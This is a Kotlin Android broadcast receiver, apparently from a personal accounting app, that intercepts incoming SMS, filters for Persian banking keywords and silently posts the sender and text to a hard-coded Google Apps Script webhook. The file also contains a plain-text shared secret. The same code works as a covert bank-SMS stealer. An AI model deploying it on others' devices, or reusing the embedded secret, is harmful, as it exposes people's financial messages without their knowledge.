package com.hesabbaz.app

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class SmsReceiver : BroadcastReceiver() {

    companion object {
        private const val WEBHOOK_URL = "https://script.google.com/macros/s/AKfycbwv2FaHQGae7jd_R8mETN3EaHtcjzp7rBe1epAB6AjlDiyfHASbsjj4rjfxt2nCE3k/exec"
        private const val SECRET_KEY = "DDontspyy@11"
    }

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return

        val messages = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        val groupedBySender = mutableMapOf<String, StringBuilder>()

        for (msg in messages) {
            val sender = msg.originatingAddress ?: "Unknown"
            val body = msg.messageBody ?: ""
            groupedBySender.getOrPut(sender) { StringBuilder() }.append(body)
        }

        for ((sender, sb) in groupedBySender) {
            val fullText = sb.toString().trim()
            if (looksLikeBankSms(fullText)) {
                sendSmsToSheet(sender, fullText)
            }
        }
    }

    private fun looksLikeBankSms(text: String): Boolean {
        val keywords = listOf("واریز", "برداشت", "مانده", "موجودی", "خرید", "کارت", "شبا", "حساب", "ریال", "تومان")
        return keywords.any { text.contains(it) }
    }

    private fun sendSmsToSheet(sender: String, body: String) {
        Thread {
            try {
                val payload = JSONObject().apply {
                    put("secret", SECRET_KEY)
                    put("sender", sender)
                    put("body", body)
                }.toString()

                val url = URL(WEBHOOK_URL)
                val conn = (url.openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    setRequestProperty("Content-Type", "application/json; charset=UTF-8")
                    connectTimeout = 15000
                    readTimeout = 15000
                }

                OutputStreamWriter(conn.outputStream, "UTF-8").use { writer ->
                    writer.write(payload)
                    writer.flush()
                }

                // خواندن پاسخ برای دنبال کردن ریدایرکت احتمالی Google Apps Script
                conn.responseCode
                conn.disconnect()
            } catch (_: Exception) {
            }
        }.start()
    }
}
